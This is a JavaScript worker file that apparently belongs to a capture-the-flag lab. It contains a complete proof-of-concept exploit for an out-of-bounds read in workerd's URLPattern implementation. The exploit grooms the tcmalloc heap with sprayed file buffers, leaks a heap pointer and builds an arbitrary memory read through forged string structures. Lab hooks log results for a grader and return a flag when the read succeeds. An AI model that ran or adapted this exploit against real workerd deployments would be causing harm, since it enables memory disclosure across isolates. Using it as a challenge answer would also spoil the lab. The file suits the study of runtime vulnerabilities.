// URLPattern OOB read

import fs from 'node:fs';

// ==== lab 附加（与公开 PoC 的唯一差异；PoC 逻辑本身原样）====
// [access] 行供容器内 supervisor 做崩溃归因（有 start 无 done = 崩溃时在途）；
// [award] 行是节点证据成立的持久记录（判分器读 workerd 日志）。
let __seq = 0;
function __access(ev, extra = "") {
  console.log(`[access] id=poc-urlpread#${ev === "start" ? ++__seq : __seq} ev=${ev}${extra ? " " + extra : ""}`);
}
function __award(node, flag) {
  if (flag) console.log(`[award] node=${node} flag=${flag}`);
}

// === SIZE CONFIGURATION ===
// Largest size class that is multiple of 24 and no stack overflow.
const BUFFER_SIZE = 0x12000;
const NUM_GROUPS = (0x12000 / 24) - 1;

// Build pattern string once (this is SLOW for 10K+ groups, so cache it)
let patternParts = [];
for (let i = 0; i < NUM_GROUPS; i++) {
  patternParts.push(`:g${i}`);
}
const PATTERN_STRING = "/" + patternParts.join("/") + "/((?<foo>x))";

// Build test URL once
let urlParts = [];
for (let i = 0; i < NUM_GROUPS; i++) {
  urlParts.push(i.toString());
}
const TEST_URL = "/" + urlParts.join("/") + "/x";

// === GLOBAL STATE ===
let urlPattern1 = null;     // URLPattern (heap leak)
let leakedHeapPtr = null;   // The heap pointer we leak from free list
let globalFillHolesFileCounter = 0;  // Global counter for unique filenames

// === CONTROLLED SIZE VALUE ===
const CONTROLLED_SIZE = 0x10n;  // Size inside the freed slot. Needs to be bigger than 8.


// === GENERIC FILL HOLES FUNCTION ===
// Fills holes by allocating files of specified size
// Uses global counter for unique filenames across multiple calls
function fillHoles(count, size) {
  const files = [];

  for (let i = 0; i < count; i++) {
    const path = `/tmp/hole_${globalFillHolesFileCounter++}.bin`;
    const fd = fs.openSync(path, 'w');
    fs.ftruncateSync(fd, size);  // NATIVE HEAP ALLOCATION!
    files.push({ fd, path });
  }

  return files;
}

// === STAGE 2: Spray files with controlled size at bytes 8-15 ===
function sprayFilesWithControlledSize(count = 500) {
  let sprayedFiles = [];

  // Prepare the data to write: 24 bytes with controlled size at offset 8
  const data = new Uint8Array(24);
  const dv = new DataView(data.buffer);
  dv.setBigUint64(0, 0n, true);              // bytes 0-7: will become next_ptr after free
  dv.setBigUint64(8, CONTROLLED_SIZE, true); // bytes 8-15: CONTROLLED SIZE (survives free!)
  dv.setBigUint64(16, 0n, true);             // bytes 16-23: disposer (null)

  for (let i = 0; i < count; i++) {
    const path = `/tmp/spray_${i}.bin`;
    const fd = fs.openSync(path, 'w');
    fs.ftruncateSync(fd, BUFFER_SIZE);       // Allocate on native heap
    fs.writeSync(fd, data, 0, 24, 0);        // Write controlled data at start
    sprayedFiles.push({ fd, path, index: i });
  }

  return sprayedFiles;
}

// === GENERIC FREE FILES FUNCTION ===
// Frees an array of files (closes fd and unlinks path)
function freeFiles(files) {
  console.log(`\n[freeFiles] Freeing ${files.length} files...`);

  for (let i = 0; i < files.length; i++) {
    const { fd, path } = files[i];
    fs.closeSync(fd);
    fs.unlinkSync(path);  // Buffer freed IMMEDIATELY!

    if (i % 100 === 0) {
      console.log(`[freeFiles] Freed ${i}/${files.length}...`);
    }
  }

  console.log(`[freeFiles] Done! ${files.length} files freed.`);
}


// === STAGE 5: Create URLPattern (nameList ~250KB) ===
function createPattern() {
  urlPattern1 = new URLPattern({ pathname: PATTERN_STRING });
  return urlPattern1;
}

// === STAGE 8: Trigger vulnerability and return OOB bytes ===
function trigger() {
  const result = urlPattern1.exec({ pathname: TEST_URL });
  const keys = Object.keys(result.pathname.groups);
  const oobKey = keys[NUM_GROUPS + 1];  // OOB read

  // Read oobKey into array ONCE to avoid multiple reads
  const oobBytes = new Uint8Array(8);
  for (let i = 0; i < 8; i++) {
    oobBytes[i] = oobKey.charCodeAt(i);
  }

  return oobBytes;
}

// === STAGE 9: Allocate many BUFFER_SIZE files ===
function allocateBuffers(count = 500) {
  const files = [];
  for (let i = 0; i < count; i++) {
    const path = `/tmp/stage9_${i}.bin`;
    const fd = fs.openSync(path, 'w');
    fs.ftruncateSync(fd, BUFFER_SIZE);
    files.push({ path, fd });
  }
  return files;
}


// === STAGE 10: Check heap pointer ===
function checkHeapPtr(oobBytes) {
  console.log(`\n[Stage 10] Checking pointer...`);

  // Extract pointer from oobBytes
  const ptr = new DataView(oobBytes.buffer).getBigUint64(0, true);
  console.log(`[Stage 10] Pointer: 0x${ptr.toString(16)}`);

  // Check if NULL
  if (ptr === 0n) {
    console.log(`[Stage 10] ❌ Pointer is NULL - exploit failed`);
    return { success: false, error: "NULL_POINTER", oobBytes };
  }

  // Check bytes 6 and 7 - should be 0 for valid heap pointer
  const byte6 = oobBytes[6];
  const byte7 = oobBytes[7];

  if (byte6 !== 0 || byte7 !== 0) {
    console.log(`[Stage 10] ❌ Pointer invalid (bytes 6,7 not zero). Bad heap layout.`);
    return { success: false, error: "INVALID_POINTER", oobBytes, ptr };
  }

  // Check bytes 3 and 4 for UTF-8 corruption
  const byte3 = oobBytes[3];
  const byte4 = oobBytes[4];
  console.log(`[Stage 10] Byte 3: 0x${byte3.toString(16)} ${byte3 >= 0x80 ? '❌ CORRUPTED' : '✅'}`);
  console.log(`[Stage 10] Byte 4: 0x${byte4.toString(16)} ${byte4 >= 0x80 ? '❌ CORRUPTED' : '✅'}`);

  if (byte3 >= 0x80 || byte4 >= 0x80) {
    console.log(`[Stage 10] ⚠️ Pointer corrupted (UTF-8). ASLR contains high value bytes.`)
    console.log(`[Stage 10] need retry`);
    return { success: false, error: "CORRUPTED_POINTER", oobBytes, ptr };
  }

  console.log(`[Stage 10] ✅ Pointer is valid!`);
  leakedHeapPtr = ptr;

  return { success: true, oobBytes, ptr };
}

// === STAGE 11: Calculate heap end address ===
function calculateHeapEnd(ptr) {
  console.log(`\n[Stage 11] Calculating heap end address...`);

  // tcmalloc allocates in 1GB regions aligned to 1GB boundary
  const oneGBMask = ~0x3FFFFFFFn;  // Mask to get 1GB aligned base
  const heapBase = ptr & oneGBMask;
  const heapEnd = heapBase + 0x40000000n;  // 1GB region

  console.log(`[Stage 11] Leaked ptr: 0x${ptr.toString(16)}`);
  console.log(`[Stage 11] Heap end:   0x${heapEnd.toString(16)}`);

  return heapEnd;
}

// === Find marker address by scanning heap ===
function findMarkerAddress(adjacentFiles2, heapEnd, magic) {
  const oneGBMask = ~0x3FFFFFFFn;
  const oneGBBase = leakedHeapPtr & oneGBMask;

  console.log(`[findMarkerAddress] Scanning for magic 0x${magic.toString(16)}...`);

  // Helper to read uint64 using adjacentFiles2
  function readUint64At(addr) {
    const testData = new Uint8Array(24);
    const testDv = new DataView(testData.buffer);
    testDv.setBigUint64(0, addr, true);
    testDv.setBigUint64(8, 9n, true);
    testDv.setBigUint64(16, 0n, true);

    for (const { fd } of adjacentFiles2) {
      fs.writeSync(fd, testData, 0, 24, 0);
    }

    const result = urlPattern1.exec({ pathname: TEST_URL });
    const keys = Object.keys(result.pathname.groups);
    const data = keys[NUM_GROUPS + 1] || "";

    const buf = new Uint8Array(8);
    for (let i = 0; i < 8; i++) buf[i] = data.charCodeAt(i);
    return new DataView(buf.buffer).getBigUint64(0, true);
  }

  // Scan from heapEnd backwards in 2MB steps
  const STEP = 0x200000n;
  let scanned = 0;

  for (let addr = heapEnd - STEP; addr >= oneGBBase; addr -= STEP) {
    const value = readUint64At(addr);

    if (scanned % 64 === 0) {
      console.log(`[findMarkerAddress] Scanned ${scanned} addresses...`);
    }

    if (value === magic) {
      console.log(`[findMarkerAddress] ✅ FOUND MAGIC at 0x${addr.toString(16)}!`);
      return { success: true, markerAddr: addr };
    }
    scanned++;
  }

  console.log(`[findMarkerAddress] ❌ Magic not found after ${scanned} addresses`);
  return { success: false };
}

// === Create 2MB marker file with magic ===
function createMarker() {
  const MAGIC = 0x4142434445464748n;  // "HGFEDCBA" - ASCII safe
  const TWO_MB = 2 * 1024 * 1024;

  const markerFd = fs.openSync(`/tmp/marker_stage12.bin`, 'w');
  fs.ftruncateSync(markerFd, TWO_MB);

  const magicBytes = new Uint8Array(8);
  new DataView(magicBytes.buffer).setBigUint64(0, MAGIC, true);
  fs.writeSync(markerFd, magicBytes, 0, 8, 0);

  return { markerFd, magic: MAGIC };
}

// === Probe files to find which one is adjacent ===
function probeAdjacentFile(adjacentFiles2, markerAddr) {
  console.log(`[probeAdjacentFile] Probing ${adjacentFiles2.length} files...`);

  function probeWithFile(fileIndex, addr) {
    const testData = new Uint8Array(24);
    const testDv = new DataView(testData.buffer);
    testDv.setBigUint64(0, addr, true);
    testDv.setBigUint64(8, 2n, true);
    testDv.setBigUint64(16, 0n, true);

    fs.writeSync(adjacentFiles2[fileIndex].fd, testData, 0, 24, 0);

    const result = urlPattern1.exec({ pathname: TEST_URL });
    const keys = Object.keys(result.pathname.groups);
    const data = keys[NUM_GROUPS + 1] || "";

    return data.length > 0 ? data.charCodeAt(0) : 0;
  }

  // Reset all files to markerAddr
  const baselineData = new Uint8Array(24);
  const baselineDv = new DataView(baselineData.buffer);
  baselineDv.setBigUint64(0, markerAddr, true);
  baselineDv.setBigUint64(8, 2n, true);
  baselineDv.setBigUint64(16, 0n, true);
  for (const { fd } of adjacentFiles2) {
    fs.writeSync(fd, baselineData, 0, 24, 0);
  }

  // Probe each file
  for (let i = 0; i < adjacentFiles2.length; i++) {
    const firstByte = probeWithFile(i, markerAddr + 1n);
    fs.writeSync(adjacentFiles2[i].fd, baselineData, 0, 24, 0);

    if (i % 50 === 0) {
      console.log(`[probeAdjacentFile] Probed ${i}/${adjacentFiles2.length} files...`);
    }

    if (firstByte === 0x47) {  // 'G' - second byte of magic
      console.log(`[probeAdjacentFile] ✅ FOUND ADJACENT FILE at index ${i}! (byte=0x${firstByte.toString(16)})`);
      const adjFd = adjacentFiles2[i].fd;
      return { success: true, adjacentFd: adjFd, fileIndex: i };
    }
  }

  console.log(`[probeAdjacentFile] ❌ No adjacent file found`);
  return { success: false };
}

// === STAGE 12: Find adjacent file from Stage 9 allocations ===
function findAdjacentFile(adjacentFiles2, heapEnd) {
  console.log(`\n[Stage 12] Finding adjacent file from ${adjacentFiles2.length} files...`);

  // Create marker file
  const { markerFd, magic } = createMarker();

  // Step 1: Find marker address
  const markerResult = findMarkerAddress(adjacentFiles2, heapEnd, magic);
  if (!markerResult.success) {
    return { success: false, error: "MARKER_NOT_FOUND" };
  }
  const foundAddr = markerResult.markerAddr;
  console.log(`[Stage 12] Marker found at: 0x${foundAddr.toString(16)}`)

  // Step 2: Probe to find which file is adjacent
  const probeResult = probeAdjacentFile(adjacentFiles2, foundAddr);
  if (!probeResult.success) {
    return { success: false, error: "ADJACENT_FILE_NOT_FOUND" };
  }

  const adjFd = probeResult.adjacentFd;
  console.log(`[Stage 12] Adjacent file fd: ${adjFd}`);

  return { success: true, adjacentFd: adjFd, markerAddr: foundAddr, magic };
}


// =============================================================================
// setupExploit()
// =============================================================================
// Uses tcmalloc free list behavior to leak a heap pointer:
// 1. Spray allocations with controlled size at bytes 8-15
// 2. Free EVERY SECOND one → prevents coalescing!
// 3. Allocate nameList in freed slot
// 4. Free remaining spray files → more holes for nameList to land in
// 5. OOB reads {next_ptr, controlled_size} → leaks heap!
// =============================================================================
function setupExploit() {
  console.log(`\n${"=".repeat(60)}`);
  console.log(`  setupExploit() `);
  console.log(`${"=".repeat(60)}`);

  // Stage 1: Fill holes with BUFFER_SIZE.
  // Empty all remaining free slots in our size class.
  console.log(`\n[Stage 1] Filling holes with BUFFER_SIZE (0x${BUFFER_SIZE.toString(16)})...`);
  fillHoles(150, BUFFER_SIZE);

  // Stage 2: Spray with controlled size
  console.log(`\n[Stage 2] Spraying files with controlled size (0x${CONTROLLED_SIZE.toString(16)})...`);
  let sprayedFiles = sprayFilesWithControlledSize(1000);

  // Stage 3: Free every SECOND sprayed file (prevents coalescing!)
  console.log(`\n[Stage 3] Freeing every SECOND file (prevents coalescing)...`);
  const remainingSprayFiles = [];
  for (let i = 0; i < sprayedFiles.length; i++) {
    if (i % 2 === 0) {
      // Free this one
      fs.closeSync(sprayedFiles[i].fd);
      fs.unlinkSync(sprayedFiles[i].path);
    } else {
      // Keep this one (guard against coalescing)
      remainingSprayFiles.push(sprayedFiles[i]);
    }
  }
  sprayedFiles = remainingSprayFiles;

  // Stage 4: Fill holes
  // So the URLPattern will land between 2 allocated sprayed files.
  console.log(`\n[Stage 4] Filling holes...`);
  fillHoles(150, BUFFER_SIZE);

  // Stage 5: Create URLPattern
  // We need nameList to be in between 2 allocated sprayed files.
  console.log(`\n[Stage 5] Creating URLPattern...`);
  createPattern();

  // Stage 6: Fill Holes. So when we free the remaining spray files, there will be no coalescing.
  console.log(`\n[Stage 6] Allocating 1000 more holes...`);
  fillHoles(1000, BUFFER_SIZE);

  // Stage 7: Free the REMAINING spray files from stage 2
  // After this, after nameList there will be a freed block.
  console.log(`\n[Stage 7] Freeing remaining ${sprayedFiles.length} files...`);
  freeFiles(sprayedFiles);

  // Stage 8: Trigger and get OOB bytes
  // ⚠️⚠️⚠️⚠️ - We need here to have the nameList be before a freed block.
  const oobBytes = trigger();

  let hexStr = "";
  for (let i = 0; i < 8; i++) {
    hexStr += oobBytes[i].toString(16).padStart(2, '0') + " ";
  }
  console.log(`[Stage 8] OOB bytes (hex): ${hexStr}`);

  // Stage 9: Allocate 500 BUFFER_SIZE files
  // ⚠️⚠️⚠️⚠️ - One of this allocations need to be adjacent to nameList.
  console.log(`\n[Stage 9] Allocating 500 files of ${BUFFER_SIZE} bytes...`);
  const adjacentFiles2 = allocateBuffers(500);
  console.log(`[Stage 9] Done - allocated ${adjacentFiles2.length} files`);

  // Stage 10: Check the pointer
  const checkResult = checkHeapPtr(oobBytes);

  if (!checkResult.success) {
    console.log(`[setupExploit] ❌ Stage 10 failed: ${checkResult.error}`);
    return checkResult;
  }

  // Stage 11: Calculate heap end address
  const heapEnd = calculateHeapEnd(checkResult.ptr);

  // Stage 12: Find adjacent file
  const adjacentResult = findAdjacentFile(adjacentFiles2, heapEnd);
  if (!adjacentResult.success) {
    console.log(`[setupExploit] ❌ Stage 12 failed: ${adjacentResult.error}`);
    return adjacentResult;
  }

  console.log(`[setupExploit] ✅ All stages complete!`);

  return {
    success: true,
    ptr: checkResult.ptr,
    heapEnd,
    oobBytes,
    adjacentFd: adjacentResult.adjacentFd,
    markerAddr: adjacentResult.markerAddr,
    magic: adjacentResult.magic,
  };
}


// =============================================================================
// arbitraryRead(adjacentFd, address, size)
// =============================================================================
function arbitraryRead(adjacentFd, address, size) {
  const req = new Uint8Array(24);
  const dv = new DataView(req.buffer);
  dv.setBigUint64(0, address, true);           // fake kj::String .ptr  -> target address
  dv.setBigUint64(8, BigInt(size) + 1n, true); // fake kj::String .size
  dv.setBigUint64(16, 0n, true);               // disposer (null)
  fs.writeSync(adjacentFd, req, 0, 24, 0);

  const result = urlPattern1.exec({ pathname: TEST_URL });
  const keys = Object.keys(result.pathname.groups);
  return keys[NUM_GROUPS + 1] || "";
}


// === MAIN ===
export default {
  async fetch(request, env) {
    if (new URL(request.url).pathname === "/health") {
      return new Response(JSON.stringify({ service: "poc-urlpread", status: "alive" }), { headers: { "Content-Type": "application/json" } });
    }
    __access("start");
    try {
    console.log("\n" + "=".repeat(70));
    console.log("  URLPattern OOB read");
    console.log("=".repeat(70));

    const leakResult = setupExploit();

    if (!leakResult.success) {
      // D05：同进程堆状态已污染，重试命中率趋零——返回未命中响应，并打印带 key 的
      // 受控重启请求行，由容器内 supervisor 延迟 1s 后拉起新进程（不在 isolate 里调
      // process.exit：workerd 请求内的 process.exit 不结束进程，实测）。
      // 攻方等 /health 的 instance 变化后重放，即全新进程首发。
      console.log(`[restart-request] key=${env.RESTART_KEY || ''} reason=urlpread-miss`);
      return new Response(JSON.stringify({
        status: 'MISS',
        hint: '统计性利用：堆布局未对齐。运行时将在约 1 秒后自动重启为全新进程；请轮询 /health，等 instance 字段变化后重放',
      }, null, 2), { status: 500, headers: { 'Content-Type': 'application/json' } });
    }

    const str = arbitraryRead(leakResult.adjacentFd, leakResult.markerAddr, 8);
    const got = new Uint8Array(8);
    for (let i = 0; i < 8; i++) got[i] = str.charCodeAt(i) & 0xff;
    const readValue = new DataView(got.buffer).getBigUint64(0, true);
    const ok = readValue === leakResult.magic;
    if (ok) __award("N2_URLPREAD", env.FLAG15_N2_URLPREAD || "");

    console.log(`[read] 0x${leakResult.markerAddr.toString(16)} -> 0x${readValue.toString(16)} ${ok ? '✅' : '❌'}`);

    return new Response(JSON.stringify({
      status: ok ? "read" : "READ_MISMATCH",
      leakedHeapPtr: "0x" + leakResult.ptr.toString(16),
      readAddr: "0x" + leakResult.markerAddr.toString(16),
      readValue: "0x" + readValue.toString(16),
      // D01 flag 下发：证据自然达成（OOB 任意读回读一致）即携带节点 flag
      flag: ok ? (env.FLAG15_N2_URLPREAD || "") : null,
    }, null, 2), {
      status: ok ? 200 : 500,
      headers: { "Content-Type": "application/json" }
    });
    } finally {
      __access("done");
    }
  }
};
